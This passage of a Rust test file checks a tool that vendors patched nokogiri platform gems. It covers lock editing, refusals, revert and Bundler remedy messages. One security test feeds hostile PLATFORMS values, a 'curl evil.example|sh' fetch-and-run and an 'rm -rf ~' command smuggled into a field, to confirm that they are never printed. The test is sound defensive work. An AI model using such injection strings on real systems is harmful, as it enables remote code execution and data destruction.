        }

        /// `platform`'s patch: the patched Ruby file and the platform's
        /// own binary, with its stub.
        fn served(platform: &'static str) -> Served {
            Served {
                platform,
                gem: Some(make_gem(&[(RB, RB_PATCHED), (SO, platform.as_bytes())])),
                stub: Some(stub(platform)),
                gem_sha512: None,
                built_from: None,
            }
        }

        /// The uuid of the patch of the platform gem `platform` that was
        /// built from the patch `source`: each platform gem of a fix has a
        /// patch of its own.
        fn build_uuid(source: &str, platform: &str) -> String {
            let tail = match platform {
                DARWIN => "da0000000001",
                LINUX => "110000000002",
                _ => "ee0000000003",
            };
            format!("{}{tail}", &source[..24])
        }

        /// A patch service answering for the fix whose source patch is
        /// `uuid`: that patch (the patched ruby gem) and the patch of each
        /// platform gem in `builds`, each a patch of its own in the shape
        /// of the wire contract: a `tarball`, a `gem-stub-gemspec`, and
        /// `rebuiltFromUuid`.
        async fn service(
            uuid: &str,
            builds: &[Served],
        ) -> (wiremock::MockServer, VendorServiceConfig) {
            use wiremock::matchers::{method, path};
            use wiremock::{Mock, ResponseTemplate};
            let server = wiremock::MockServer::start().await;
            let mut results = serde_json::Map::new();
            let mut mocks = Vec::new();
            let mut serve = |route: &str, bytes: Vec<u8>| {
                mocks.push(
                    Mock::given(method("GET"))
                        .and(path(route.to_string()))
                        .respond_with(ResponseTemplate::new(200).set_body_bytes(bytes)),
                );
            };
            let base = format!("/patch/gem/nokogiri/1.18.10/tok/{uuid}");
            let ruby_gem = make_gem(&[(RB, RB_PATCHED), (C, &b"patched C\n"[..])]);
            let route = format!("{base}/nokogiri-1.18.10.gem");
            results.insert(
                uuid.to_string(),
                serde_json::json!({
                    "status": "granted",
                    "purl": NOKO,
                    "url": format!("{}{route}", server.uri()),
                    "rebuiltFromUuid": null,
                    "artifacts": [{
                        "kind": "tarball", "url": format!("{}{route}", server.uri()),
                        "integrity": { "sha512": sri_sha512(&ruby_gem) }
                    }]
                }),
            );
            serve(&route, ruby_gem);
            for build in builds {
                let platform = build.platform;
                let member = build_uuid(uuid, platform);
                let base = format!("/patch/gem/nokogiri/1.18.10/tok/{member}");
                let mut artifacts = Vec::new();
                let files = [
                    ("tarball", "gem", &build.gem, &build.gem_sha512),
                    ("gem-stub-gemspec", "gemspec", &build.stub, &None),
                ];
                for (kind, ext, bytes, sha512) in files {
                    let Some(bytes) = bytes else { continue };
                    let route = format!("{base}/nokogiri-1.18.10-{platform}.{ext}");
                    let sha512 = sha512.clone().unwrap_or_else(|| sri_sha512(bytes));
                    artifacts.push(serde_json::json!({
                        "kind": kind,
                        "url": format!("{}{route}", server.uri()),
                        "contentType": "application/octet-stream",
                        "sizeBytes": bytes.len(),
                        "integrity": { "sha512": sha512 }
                    }));
                    serve(&route, bytes.clone());
                }
                let gem_url = format!("{}{base}/nokogiri-1.18.10-{platform}.gem", server.uri());
                results.insert(
                    member,
                    serde_json::json!({
                        "status": if build.gem.is_some() { "granted" } else { "pending_build" },
                        "purl": format!("pkg:gem/nokogiri@1.18.10?platform={platform}"),
                        "url": build.gem.as_ref().map(|_| gem_url),
                        "rebuiltFromUuid": match build.built_from {
                            Some("") => serde_json::Value::Null,
                            built_from => built_from.unwrap_or(uuid).into(),
                        },
                        "artifacts": artifacts
                    }),
                );
            }
            for mock in mocks {
                mock.mount(&server).await;
            }
            // One answer per patch asked about: `not_found` for a patch
            // the service does not have.
            Mock::given(method("POST"))
                .and(path("/v0/orgs/acme/patches/package"))
                .respond_with(move |request: &wiremock::Request| {
                    let body: serde_json::Value =
                        serde_json::from_slice(&request.body).unwrap_or_default();
                    let asked: serde_json::Map<String, serde_json::Value> = body["uuids"]
                        .as_array()
                        .into_iter()
                        .flatten()
                        .filter_map(|uuid| uuid.as_str())
                        .map(|uuid| {
                            let answer = results
                                .get(uuid)
                                .cloned()
                                .unwrap_or_else(|| serde_json::json!({ "status": "not_found" }));
                            (uuid.to_string(), answer)
                        })
                        .collect();
                    ResponseTemplate::new(200)
                        .set_body_json(serde_json::json!({ "results": asked }))
                })
                .mount(&server)
                .await;
            let cfg = gem_service_cfg(&server.uri(), VendorSource::Service, false);
            (server, cfg)
        }

        /// A source that is not installed (a lock-only checkout).
        fn not_installed(root: &Path) -> PathBuf {
            root.join(".socket/vendor/.uninstalled")
        }

        /// The records of the patches of the two platform gems the fixture
        /// lock names, each built from `record`'s patch and patching the
        /// same files of its own gem.
        fn build_records(record: &PatchRecord) -> Vec<(&'static str, PatchRecord)> {
            [DARWIN, LINUX]
                .into_iter()
                .map(|platform| {
                    let build = PatchRecord {
                        uuid: build_uuid(&record.uuid, platform),
                        ..record.clone()
                    };
                    (platform, build)
                })
                .collect()
        }

        async fn vendor(
            root: &Path,
            installed: &Path,
            record: &PatchRecord,
            cfg: &VendorServiceConfig,
            dry_run: bool,
        ) -> VendorOutcome {
            let records = build_records(record);
            let builds: Vec<GemBuildPatch<'_>> = records
                .iter()
                .map(|(platform, record)| GemBuildPatch { platform, record })
                .collect();
            vendor_with(root, installed, record, &builds, cfg, dry_run).await
        }

        /// [`vendor`] with the platform patches at hand named (`builds`).
        async fn vendor_with(
            root: &Path,
            installed: &Path,
            record: &PatchRecord,
            builds: &[GemBuildPatch<'_>],
            cfg: &VendorServiceConfig,
            dry_run: bool,
        ) -> VendorOutcome {
            vendor_as(NOKO, root, installed, record, builds, cfg, dry_run).await
        }

        /// [`vendor_with`] through the patch record of `purl`.
        async fn vendor_as(
            purl: &str,
            root: &Path,
            installed: &Path,
            record: &PatchRecord,
            builds: &[GemBuildPatch<'_>],
            cfg: &VendorServiceConfig,
            dry_run: bool,
        ) -> VendorOutcome {
            let blobs = root.join("no-blobs");
            let sources = PatchSources::blobs_only(&blobs);
            let outcome = vendor_gem_builds(
                purl,
                installed,
                root,
                record,
                builds,
                &sources,
                "2026-06-09T00:00:00Z",
                dry_run,
                false,
                Some(cfg),
            )
            .await;
            ts::assert_fresh_vendor_in_use(root, &outcome, dry_run).await;
            outcome
        }

        async fn text(path: PathBuf) -> String {
            tokio::fs::read_to_string(path).await.unwrap()
        }

        /// Vendor the project at `root` from `cfg`'s service and persist the
        /// ledger entry the way the CLI does (carry-forward included).
        async fn vendor_and_persist(
            root: &Path,
            record: &PatchRecord,
            cfg: &VendorServiceConfig,
        ) -> VendorEntry {
            let (result, entry, _) =
                unwrap_done(vendor(root, &not_installed(root), record, cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            ts::persist(root, NOKO, entry.expect("a ledger entry")).await;
            crate::vendor::load_state(root).await.unwrap().entries[NOKO].clone()
        }

        /// The capability: every platform block moves into one PATH section,
        /// each platform gets its prebuild tree and stub, the ledger records
        /// the platforms and (when the lock had them) every registry
        /// CHECKSUMS line, a second run is a no-op, the copy verifies, and
        /// revert restores the Gemfile and the lock byte for byte.
        #[tokio::test]
        async fn vendors_from_prebuilds_and_reverts_byte_for_byte() {
            let registry = checksums(&sha('a'), &sha('b'));
            for before in [None, Some(registry.as_str())] {
                let lock_before = lock(before);
                let (_tmp, root, record) = project(&lock_before).await;
                let (server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
                let (result, entry, warnings) =
                    unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
                assert!(result.success, "{:?}", result.error);
                let entry = entry.expect("a ledger entry");

                // One prebuild tree per platform, each with its own stub.
                let rel = rel(UUID);
                for platform in [DARWIN, LINUX] {
                    let tree = root.join(&rel).join(platform);
                    assert_eq!(tokio::fs::read(tree.join(RB)).await.unwrap(), RB_PATCHED);
                    assert_eq!(
                        tokio::fs::read(tree.join(SO)).await.unwrap(),
                        platform.as_bytes()
                    );
                    assert_eq!(
                        tokio::fs::read(tree.join("nokogiri.gemspec"))
                            .await
                            .unwrap(),
                        stub(platform)
                    );
                }
                assert!(!root.join(&rel).join("nokogiri.gemspec").exists());

                // The pair edit.
                assert_eq!(
                    text(root.join(GEMFILE)).await,
                    GEMFILE_NOKO.replace(
                        "gem \"nokogiri\", \"~> 1.18\"",
                        &format!("gem \"nokogiri\", \"1.18.10\", path: \"{rel}\"")
                    )
                );
                let bare = before.map(|_| checksums("", ""));
                assert_eq!(
                    text(root.join(GEMFILE_LOCK)).await,
                    vendored(&rel, bare.as_deref())
                );

                // The ledger entry: per platform, the patch its tree was
                // built from, the sha512 of that patch's gem and stub, and
                // its record. The entry itself is the fix's source patch.
                assert_eq!(entry.gem_tree_platforms(), [DARWIN, LINUX]);
                assert_eq!(entry.uuid, UUID);
                assert!(entry.gem_platforms.is_empty());
                for built in &entry.gem_builds {
                    assert_eq!(built.uuid, build_uuid(UUID, &built.platform));
                    assert!(built.gem_integrity.starts_with("sha512-"), "{built:?}");
                    assert!(built.gemspec_integrity.starts_with("sha512-"), "{built:?}");
                    let own = built.record.as_ref().expect("the platform patch's record");
                    assert_eq!(own.uuid, built.uuid);
                }
                assert_eq!(entry.artifact.path, rel);
                let inventory = entry.artifact.file_inventory.as_ref().expect("inventory");
                let inventoried: Vec<&str> = inventory.keys().map(String::as_str).collect();
                assert_eq!(
                    inventoried,
                    [
                        "arm64-darwin/lib/nokogiri/nokogiri.so",
                        "arm64-darwin/lib/nokogiri/version.rb",
                        "arm64-darwin/nokogiri.gemspec",
                        "x86_64-linux-gnu/lib/nokogiri/nokogiri.so",
                        "x86_64-linux-gnu/lib/nokogiri/version.rb",
                        "x86_64-linux-gnu/nokogiri.gemspec",
                    ]
                );
                let checksum_record = entry
                    .wiring
                    .iter()
                    .find(|w| w.kind == LOCK_CHECKSUM_WIRING_KIND);
                match before {
                    None => assert!(checksum_record.is_none(), "{checksum_record:?}"),
                    Some(_) => {
                        let rec = checksum_record.expect("a checksum record");
                        assert_eq!(
                            rec.original,
                            Some(serde_json::json!([
                                format!("  nokogiri (1.18.10-arm64-darwin){}", sha('a')),
                                format!("  nokogiri (1.18.10-x86_64-linux-gnu){}", sha('b')),
                            ]))
                        );
                        assert_eq!(
                            rec.new,
                            Some(serde_json::json!([
                                "  nokogiri (1.18.10-arm64-darwin)",
                                "  nokogiri (1.18.10-x86_64-linux-gnu)",
                            ]))
                        );
                    }
                }
                assert!(
                    warnings
                        .iter()
                        .any(|w| w.code == "vendor_prebuilt_downloaded"
                            && w.detail.contains(DARWIN)
                            && w.detail.contains(LINUX)),
                    "{warnings:?}"
                );

                // The ledger round trip through state.json.
                ts::persist(&root, NOKO, entry.clone()).await;
                let saved = crate::vendor::load_state(&root).await.unwrap().entries[NOKO].clone();
                assert_eq!(saved, entry);
                assert!(text(root.join(".socket/vendor/state.json"))
                    .await
                    .contains("\"gemBuilds\""));

                // Verification and discovery: one vendored reference.
                assert_eq!(
                    check_vendored_artifact(&root, &saved, &record).await,
                    ArtifactHealth::Healthy
                );
                let found = crate::vex::discover::discover_patched_refs(&root).await;
                let refs: Vec<_> = found
                    .refs
                    .iter()
                    .map(|r| (r.purl.as_str(), r.uuid.as_str(), r.artifact_rel.as_deref()))
                    .collect();
                assert_eq!(
                    refs,
                    [("pkg:gem/nokogiri@1.18.10", UUID, Some(rel.as_str()))]
                );
                assert!(found.diagnostics.is_empty(), "{:?}", found.diagnostics);

                // A second run changes nothing and asks the service nothing.
                let requests = ts::request_count(&server).await;
                let snapshot = ts::tree_snapshot(&root);
                let (again, entry, warnings) =
                    unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
                assert!(again.success, "{:?}", again.error);
                assert!(entry.is_none() && warnings.is_empty(), "{warnings:?}");
                assert_eq!(ts::tree_snapshot(&root), snapshot);
                assert_eq!(ts::request_count(&server).await, requests);

                // Revert: both files byte for byte, the trees gone.
                let reverted = revert_gem(&saved, &root, false).await;
                assert!(reverted.success, "{:?}", reverted.error);
                assert!(reverted.warnings.is_empty(), "{:?}", reverted.warnings);
                assert_eq!(text(root.join(GEMFILE)).await, GEMFILE_NOKO);
                assert_eq!(text(root.join(GEMFILE_LOCK)).await, lock_before);
                assert!(!root.join(".socket/vendor/gem").exists());
            }
        }

        /// Every locked platform needs a patch of the fix, with its gem and
        /// its stub. While one of them has none (no patch of it at all, one
        /// the service does not serve yet, one with no stub, one built from
        /// another fix), a dry run and a wet run both leave the gem alone
        /// under the benign pending code: they name the gem and what each
        /// platform lacks, ask the service for the package references and
        /// nothing else, and write nothing.
        #[tokio::test]
        async fn a_locked_platform_without_a_patch_is_a_skip_that_downloads_nothing() {
            let cases: [(Vec<Served>, Vec<&str>); 5] = [
                (
                    Vec::new(),
                    vec![
                        "`arm64-darwin`: its patched gem is not available (not_found)",
                        "`x86_64-linux-gnu`: its patched gem is not available (not_found)",
                        "no locked platform has one",
                    ],
                ),
                (
                    vec![served(DARWIN)],
                    vec![
                        "(`x86_64-linux-gnu`: its patched gem is not available (not_found); \
                         `arm64-darwin` has one)",
                    ],
                ),
                (
                    vec![
                        served(DARWIN),
                        Served {
                            stub: None,
                            ..served(LINUX)
                        },
                    ],
                    vec!["`x86_64-linux-gnu`: its patch serves no stub gemspec"],
                ),
                (
                    vec![
                        served(DARWIN),
                        Served {
                            gem: None,
                            ..served(LINUX)
                        },
                    ],
                    vec!["`x86_64-linux-gnu`: its patched gem is still being built"],
                ),
                (
                    vec![
                        served(DARWIN),
                        Served {
                            built_from: Some(UUID_B),
                            ..served(LINUX)
                        },
                    ],
                    vec![
                        "`x86_64-linux-gnu`: its patch ",
                        " belongs to another fix (it was built from b0b0b0b0-0000-4000-8000-000000000002)",
                    ],
                ),
            ];
            for (builds, expected) in cases {
                let (_tmp, root, record) = project(&lock(Some(&checksums(&sha('a'), "")))).await;
                let before = ts::tree_snapshot(&root);
                let (server, cfg) = service(UUID, &builds).await;
                for dry_run in [true, false] {
                    let asked = ts::request_count(&server).await;
                    let (code, detail) = unwrap_refused(
                        vendor(&root, &not_installed(&root), &record, &cfg, dry_run).await,
                    );
                    assert_eq!(code, "vendor_prebuilt_platform_pending", "{detail}");
                    assert!(crate::vendor::is_unserved(code));
                    assert!(crate::vendor::refusals::refusal_is_benign(code));
                    assert!(
                        detail.starts_with(
                            "no patch of this fix is available for every platform gem of \
                             `nokogiri` that Gemfile.lock locks ("
                        ),
                        "{detail}"
                    );
                    for text in &expected {
                        assert!(detail.contains(text), "{detail}");
                    }
                    assert_eq!(ts::tree_snapshot(&root), before, "dry_run={dry_run}");
                    assert_eq!(
                        ts::request_count(&server).await,
                        asked + 2,
                        "one package reference per platform's patch: no gem is downloaded"
                    );
                }
            }

            // A platform with no patch among the run's records: the service
            // is not even asked.
            let (_tmp, root, record) = project(&lock(None)).await;
            let before = ts::tree_snapshot(&root);
            let (server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let records = build_records(&record);
            let darwin = GemBuildPatch {
                platform: records[0].0,
                record: &records[0].1,
            };
            for builds in [&[darwin][..], &[][..]] {
                let (code, detail) = unwrap_refused(
                    vendor_with(&root, &not_installed(&root), &record, builds, &cfg, false).await,
                );
                assert_eq!(code, "vendor_prebuilt_platform_pending", "{detail}");
                assert!(
                    detail.contains("`x86_64-linux-gnu`: no patch on offer"),
                    "{detail}"
                );
                assert_eq!(ts::tree_snapshot(&root), before);
            }
            assert_eq!(ts::request_count(&server).await, 0);
        }

        /// A copy the lock is ALREADY wired to cannot wait for a patch.
        /// When one of its trees is lost and the service does not serve the
        /// patch of that platform, the rebuild is the plain miss, a failure,
        /// dry run or not, and what is left of the copy stays as it was.
        #[tokio::test]
        async fn a_wired_copy_that_cannot_be_rebuilt_fails_instead_of_skipping() {
            let (_tmp, root, record) = project(&lock(None)).await;
            let (_server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            vendor_and_persist(&root, &record, &cfg).await;
            tokio::fs::remove_dir_all(root.join(rel(UUID)).join(LINUX))
                .await
                .unwrap();
            let before = ts::tree_snapshot(&root);
            let (_server, cfg) = service(UUID, &[served(DARWIN)]).await;
            for dry_run in [true, false] {
                let (code, detail) = unwrap_refused(
                    vendor(&root, &not_installed(&root), &record, &cfg, dry_run).await,
                );
                assert_eq!(code, "vendor_prebuilt_required", "{detail}");
                assert!(
                    detail.contains("`x86_64-linux-gnu`: its patched gem is not available"),
                    "{detail}"
                );
                assert_eq!(ts::tree_snapshot(&root), before, "dry_run={dry_run}");
            }
        }

        /// The layout is wired only for a lock written by a bundler it was
        /// run against: a lock that names an older one, or none, is refused
        /// by the version it needs, from the lock alone (so before a
        /// takeover too), with the service not asked and nothing written.
        #[tokio::test]
        async fn a_lock_from_a_bundler_older_than_the_layout_is_verified_on_is_refused() {
            for (bundled_with, says) in [
                ("BUNDLED WITH\n   2.2.33\n", "was written by Bundler 2.2.33"),
                ("BUNDLED WITH\n   1.17.3\n", "was written by Bundler 1.17.3"),
                ("", "does not say which Bundler wrote it"),
            ] {
                let old = lock(None).replace("BUNDLED WITH\n   2.5.22\n", bundled_with);
                let (_tmp, root, record) = project(&old).await;
                let before = ts::tree_snapshot(&root);
                let (server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
                for dry_run in [true, false] {
                    let (code, detail) = unwrap_refused(
                        vendor(&root, &not_installed(&root), &record, &cfg, dry_run).await,
                    );
                    assert_eq!(code, "platform_gem_unsupported", "{detail}");
                    assert!(detail.contains(says), "{detail}");
                    assert!(detail.contains("needs Bundler 2.3 or later"), "{detail}");
                }
                assert_eq!(ts::tree_snapshot(&root), before);
                assert_eq!(ts::request_count(&server).await, 0);
                let early = gem_platform_lock_refusals(&root, &[NOKO]).await;
                assert_eq!(early.len(), 1, "{early:?}");
                assert_eq!(early[0].1 .0, "platform_gem_unsupported");
            }
            // The floor itself, and a gem the lock does not pin as platform
            // gems, whatever bundler wrote it.
            let floor = lock(None).replace("   2.5.22\n", "   2.3.0\n");
            let (_tmp, root, record) = project(&floor).await;
            let (_server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let (result, ..) =
                unwrap_done(vendor(&root, &not_installed(&root), &record, &cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            let locked = LockedGem {
                plain: true,
                platforms: Vec::new(),
            };
            assert!(platform_lock_refusal("rack", "3.2.6", &locked, "").is_none());
        }

        /// A plain `name (version)` entry beside the platform ones is the
        /// ruby platform, which no prebuilt tree serves: refused by name
        /// before the service is asked, with nothing written.
        #[tokio::test]
        async fn a_plain_entry_beside_the_platform_gems_is_refused() {
            let with_plain = lock(None)
                .replace(
                    "  specs:\n",
                    "  specs:\n    nokogiri (1.18.10)\n      mini_portile2 (~> 2.8.2)\n      racc (~> 1.4)\n",
                )
                .replace("  arm64-darwin\n", "  arm64-darwin\n  ruby\n");
            let (_tmp, root, record) = project(&with_plain).await;
            let before = ts::tree_snapshot(&root);
            let (server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            for dry_run in [true, false] {
                let (code, detail) = unwrap_refused(
                    vendor(&root, &not_installed(&root), &record, &cfg, dry_run).await,
                );
                assert_eq!(code, "platform_gem_unsupported");
                assert!(
                    detail.contains("`nokogiri (1.18.10)` (the ruby platform)"),
                    "{detail}"
                );
                assert!(
                    detail.contains("`nokogiri (1.18.10-arm64-darwin)`"),
                    "{detail}"
                );
            }
            assert_eq!(ts::tree_snapshot(&root), before);
            assert_eq!(ts::request_count(&server).await, 0);
            assert!(
                service_preflight(NOKO, &not_installed(&root), &root, &record)
                    .await
                    .is_none(),
                "no download is planned for a gem the backend refuses first"
            );
            // The same refusal is the CLI's to raise before a takeover, and
            // a lock that pins platform gems alone has none.
            let early = gem_platform_lock_refusals(&root, &[NOKO, PURL]).await;
            assert_eq!(early.len(), 1, "{early:?}");
            assert_eq!(early[0].0, NOKO);
            assert_eq!(early[0].1 .0, "platform_gem_unsupported");
            assert!(early[0].1 .1.contains("(the ruby platform)"), "{early:?}");
            tokio::fs::write(root.join(GEMFILE_LOCK), lock(None))
                .await
                .unwrap();
            assert!(gem_platform_lock_refusals(&root, &[NOKO]).await.is_empty());
            // The lock edit refuses the shape on its own too.
            let err = edit_lock(&with_plain, "nokogiri", "1.18.10", &rel(UUID))
                .err()
                .expect("a plain entry beside platform ones must fail closed");
            assert!(err.contains("platform-suffixed"), "{err}");
        }

        /// The lock Bundler 4 writes for nokogiri 1.19.7 and thruster 0.1.28
        /// (#2284), with `platforms` as its `PLATFORMS` lines. thruster has
        /// no build for 32-bit ARM, so Bundler keeps its plain entry for
        /// `arm-linux-gnu` and `arm-linux-musl` whether or not `ruby` is
        /// locked. `noko_plain` adds nokogiri's plain entry, which Bundler
        /// keeps for `ruby` alone.
        fn rails_lock(platforms: &[&str], noko_plain: bool) -> String {
            let mut specs = String::new();
            if noko_plain {
                specs.push_str(
                    "    nokogiri (1.19.7)\n      mini_portile2 (~> 2.8.2)\n      racc (~> 1.4)\n",
                );
            }
            for platform in [
                "aarch64-linux-gnu",
                "aarch64-linux-musl",
                "arm-linux-gnu",
                "arm-linux-musl",
                "arm64-darwin",
                "x86_64-darwin",
                "x86_64-linux-gnu",
                "x86_64-linux-musl",
            ] {
                specs.push_str(&format!(
                    "    nokogiri (1.19.7-{platform})\n      racc (~> 1.4)\n"
                ));
            }
            specs.push_str("    racc (1.8.1)\n    thruster (0.1.28)\n");
            for platform in [
                "aarch64-linux",
                "arm64-darwin",
                "x86_64-darwin",
                "x86_64-linux",
            ] {
                specs.push_str(&format!("    thruster (0.1.28-{platform})\n"));
            }
            let platforms: String = platforms.iter().map(|p| format!("  {p}\n")).collect();
            format!(
                "GEM\n  remote: https://rubygems.org/\n  specs:\n{specs}\nPLATFORMS\n{platforms}\nDEPENDENCIES\n  nokogiri (= 1.19.7)\n  thruster (= 0.1.28)\n\nBUNDLED WITH\n  4.0.18\n"
            )
        }

        const RAILS_PLATFORMS: [&str; 10] = [
            "aarch64-linux",
            "aarch64-linux-gnu",
            "aarch64-linux-musl",
            "arm-linux-gnu",
            "arm-linux-musl",
            "arm64-darwin",
            "ruby",
            "x86_64-darwin",
            "x86_64-linux-gnu",
            "x86_64-linux-musl",
        ];

        /// The plain-entry refusal of `name` in `lock`.
        fn plain_entry_detail(lock: &str, name: &str, version: &str) -> String {
            let locked = locked_gem(&crate::formats::gem::parse(lock), name, version);
            assert!(locked.plain, "{name} must hold a plain entry");
            let (code, detail) = platform_lock_refusal(name, version, &locked, lock)
                .expect("a plain entry beside platform gems is refused");
            assert_eq!(code, "platform_gem_unsupported");
            detail
        }

        /// #2284: Bundler keeps the plain entry for every locked platform
        /// that none of the gem's builds serves, not only for `ruby`. The
        /// remedy names each of them, so following it clears the entry. A
        /// gem whose builds cover every platform but `ruby` keeps the
        /// one-platform remedy.
        #[test]
        fn the_plain_entry_remedy_names_every_platform_no_build_serves() {
            for eol in ["\n", "\r\n"] {
                let lock = rails_lock(&RAILS_PLATFORMS, true).replace('\n', eol);
                let thruster = plain_entry_detail(&lock, "thruster", "0.1.28");
                assert!(
                    thruster.contains(
                        "(`bundle lock --remove-platform arm-linux-gnu arm-linux-musl ruby`)"
                    ),
                    "{thruster}"
                );
                assert!(
                    thruster.contains("`arm-linux-gnu`, `arm-linux-musl`, `ruby`"),
                    "{thruster}"
                );
                assert!(thruster.ends_with("to vendor thruster"), "{thruster}");
                let nokogiri = plain_entry_detail(&lock, "nokogiri", "1.19.7");
                assert!(
                    nokogiri.ends_with(
                        "Remove the ruby platform from the lock (`bundle lock --remove-platform ruby`) to vendor nokogiri"
                    ),
                    "{nokogiri}"
                );
            }
        }

        /// #2284, after `bundle lock --remove-platform ruby` was followed
        /// (and the lock Bundler 4 writes for the project from the start):
        /// `ruby` is not a locked platform, so the remedy must not name it.
        /// Running that command again fails.
        #[test]
        fn the_plain_entry_remedy_never_names_a_ruby_platform_the_lock_lacks() {
            let without_ruby: Vec<&str> = RAILS_PLATFORMS
                .iter()
                .copied()
                .filter(|p| *p != "ruby")
                .collect();
            let lock = rails_lock(&without_ruby, false);
            let detail = plain_entry_detail(&lock, "thruster", "0.1.28");
            assert!(
                detail.contains("(`bundle lock --remove-platform arm-linux-gnu arm-linux-musl`)"),
                "{detail}"
            );
            assert!(!detail.contains("--remove-platform ruby"), "{detail}");
            assert!(!detail.contains("Remove the ruby platform"), "{detail}");
        }

        /// When the lock names no platform to point at (every locked
        /// platform is served, or the lock has no `PLATFORMS`), the remedy
        /// names none: it says what keeps the entry and leaves the
        /// platform open.
        #[test]
        fn the_plain_entry_remedy_names_no_platform_it_cannot_find() {
            let served = rails_lock(&["arm64-darwin", "x86_64-linux-gnu"], false);
            let no_section =
                served.replace("PLATFORMS\n  arm64-darwin\n  x86_64-linux-gnu\n\n", "");
            assert!(!no_section.contains("PLATFORMS"));
            for lock in [served, no_section] {
                let detail = plain_entry_detail(&lock, "thruster", "0.1.28");
                assert!(
                    detail.contains("(`bundle lock --remove-platform <platform>`)"),
                    "{detail}"
                );
                assert!(!detail.contains("--remove-platform ruby"), "{detail}");
            }
        }

        /// SECURITY: `PLATFORMS` is a committed, tamper-able section, and
        /// the remedy is a command the user copies. A platform that is not
        /// a plain gem token, or that starts like an option, is never
        /// printed; the remedy says a platform it did not name may keep
        /// the entry.
        #[test]
        fn the_plain_entry_remedy_prints_no_unsafe_platform() {
            let lock = rails_lock(
                &[
                    "arm-linux-gnu",
                    "$(curl evil.example|sh)",
                    "x; rm -rf ~",
                    "--linux",
                    "-darwin",
                    "ruby",
                ],
                false,
            );
            let detail = plain_entry_detail(&lock, "thruster", "0.1.28");
            assert!(
                detail.contains("(`bundle lock --remove-platform arm-linux-gnu ruby`)"),
                "{detail}"
            );
            for unsafe_text in ["curl", "rm -rf", "--linux", " -darwin", "`-darwin"] {
                assert!(!detail.contains(unsafe_text), "{detail}");
            }
            assert!(
                detail.ends_with(
                    "another locked platform keeps it as well: remove that one the same way"
                ),
                "{detail}"
            );
        }

        /// A `PLATFORMS` line the lock repeats (a hand-merged lock) is
        /// named once: Bundler refuses `--remove-platform ruby ruby`.
        #[test]
        fn the_plain_entry_remedy_names_a_repeated_platform_once() {
            let lock = rails_lock(&["arm64-darwin", "ruby", "x86_64-linux-gnu", "ruby"], true);
            let detail = plain_entry_detail(&lock, "nokogiri", "1.19.7");
            assert!(
                detail.ends_with(
                    "Remove the ruby platform from the lock (`bundle lock --remove-platform ruby`) to vendor nokogiri"
                ),
                "{detail}"
            );
            let lock = rails_lock(&["arm-linux-gnu", "ruby", "arm-linux-gnu", "ruby"], false);
            let detail = plain_entry_detail(&lock, "thruster", "0.1.28");
            assert!(
                detail.contains("(`bundle lock --remove-platform arm-linux-gnu ruby`)"),
                "{detail}"
            );
        }

        /// One platform other than `ruby` is worded as one.
        #[test]
        fn the_plain_entry_remedy_words_one_platform_as_one() {
            let lock = rails_lock(
                &["arm-linux-musl", "arm64-darwin", "x86_64-linux-gnu"],
                false,
            );
            let detail = plain_entry_detail(&lock, "thruster", "0.1.28");
            assert!(
                detail.ends_with(
                    "Bundler keeps that entry for the locked platform `arm-linux-musl`, which none of those builds serves. Remove it from the lock, if the project is not installed there (`bundle lock --remove-platform arm-linux-musl`), to vendor thruster"
                ),
                "{detail}"
            );
        }

        /// A locked platform of a system the platform port cannot read
        /// (FreeBSD) may keep the plain entry too. It is not named, and the
        /// remedy does not promise that the named ones are all of them.
        #[test]
        fn the_plain_entry_remedy_says_when_it_could_not_read_a_platform() {
            let lock = rails_lock(&["ruby", "x86_64-freebsd-14", "x86_64-linux-gnu"], true);
            for (name, version) in [("nokogiri", "1.19.7"), ("thruster", "0.1.28")] {
                let detail = plain_entry_detail(&lock, name, version);
                assert!(
                    detail.contains("(`bundle lock --remove-platform ruby`)"),
                    "{detail}"
                );
                assert!(!detail.contains("`x86_64-freebsd-14`"), "{detail}");
                assert!(
                    detail.ends_with(&format!(
                        "to vendor {name}. If the plain entry stays, another locked platform keeps it as well: remove that one the same way"
                    )),
                    "{detail}"
                );
            }
        }

        /// A native gem locked for the ruby platform alone is still refused,
        /// whatever the service has: bundler would build it from source, and
        /// never does for a `path:` gem. The service is not asked.
        #[tokio::test]
        async fn a_native_gem_locked_only_for_the_ruby_platform_stays_refused() {
            let plain = lock(None).replace(
                BLOCKS,
                "    nokogiri (1.18.10)\n      mini_portile2 (~> 2.8.2)\n      racc (~> 1.4)\n",
            );
            let (tmp, root, record) = project(&plain).await;
            let installed = tmp
                .path()
                .join("gem_home/gems/nokogiri-1.18.10-arm64-darwin");
            tokio::fs::create_dir_all(&installed).await.unwrap();
            let before = ts::tree_snapshot(&root);
            let (server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let (code, detail) =
                unwrap_refused(vendor(&root, &installed, &record, &cfg, false).await);
            assert_eq!(code, "platform_gem_unsupported");
            assert!(detail.contains("nokogiri-1.18.10-arm64-darwin"), "{detail}");
            assert_eq!(ts::tree_snapshot(&root), before);
            assert_eq!(ts::request_count(&server).await, 0);
        }

        /// The installed copy of a platform-locked gem is a platform gem dir
        /// (`gems/nokogiri-1.18.10-arm64-darwin`): it vendors, from the
        /// prebuilds and not from that dir. No archive download is planned
        /// and the ruby gem is never downloaded: the package reference
        /// names the prebuilds, and they are all that is fetched.
        #[tokio::test]
        async fn an_installed_platform_gem_dir_vendors_from_the_prebuilds() {
            let (tmp, root, record) = project(&lock(None)).await;
            let installed = tmp
                .path()
                .join("gem_home/gems/nokogiri-1.18.10-arm64-darwin");
            tokio::fs::create_dir_all(installed.join("lib/nokogiri"))
                .await
                .unwrap();
            tokio::fs::write(installed.join(RB), RB_PRISTINE)
                .await
                .unwrap();
            assert_eq!(
                service_preflight(NOKO, &installed, &root, &record).await,
                None
            );
            let (server, cfg) = service(UUID, &[served(DARWIN), served(LINUX)]).await;
            let (result, entry, _) =
                unwrap_done(vendor(&root, &installed, &record, &cfg, false).await);
            assert!(result.success, "{:?}", result.error);
            assert_eq!(entry.unwrap().gem_tree_platforms(), [DARWIN, LINUX]);
